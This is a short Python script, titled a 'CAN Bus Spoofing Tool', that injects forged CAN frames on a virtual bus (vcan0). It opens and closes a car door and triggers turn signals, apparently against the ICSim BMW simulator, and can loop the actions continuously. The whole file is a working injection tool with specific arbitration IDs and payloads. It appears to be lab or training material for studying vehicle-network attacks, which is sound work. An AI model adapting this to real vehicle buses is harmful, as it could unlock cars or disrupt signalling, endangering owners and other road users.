import can
import time
import argparse
import logging

# Setup logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

# Define CAN actions as functions
# Messages are for ICSim BMW
def open_door(bus):
    msg = can.Message(
        arbitration_id=0x19B,
        data=[0x00, 0x00, 0x0D],
        is_extended_id=False
    )
    bus.send(msg)
    logging.info("Opened Right Front Door")

def close_door(bus):
    msg = can.Message(
        arbitration_id=0x19B,
        data=[0x00, 0x00, 0x0F],
        is_extended_id=False
    )
    bus.send(msg)
    logging.info("Closed Right Front Door")

def send_left(bus):
    msg = can.Message(
        arbitration_id=0x188,
        data=[0x01],
        is_extended_id=False
    )
    bus.send(msg)
    logging.info("Sent Left Turn Signal")

def send_right(bus):
    msg = can.Message(
        arbitration_id=0x188,
        data=[0x02],
        is_extended_id=False
    )
    bus.send(msg)
    logging.info("Sent Right Turn Signal")

# Parse CLI input
parser = argparse.ArgumentParser(description="CAN Bus Spoofing Tool")
parser.add_argument('--action', type=str, required=True,
                    choices=['left', 'right', 'open_door', 'close_door', 'loop'],
                    help='Spoofing action to perform')
args = parser.parse_args()

# Run based on user input
with can.Bus(channel='vcan0', interface='socketcan') as bus:
    try:
        if args.action == 'left':
            send_left(bus)
        elif args.action == 'right':
            send_right(bus)
        elif args.action == 'open_door':
            open_door(bus)
        elif args.action == 'close_door':
            close_door(bus)
        elif args.action == 'loop':
            while True:
                send_left(bus)
                time.sleep(1)
                send_right(bus)
                time.sleep(1)
                close_door(bus)
                time.sleep(2)
                open_door(bus)
                time.sleep(2)
    except KeyboardInterrupt:
        logging.info("\nStopped by user")
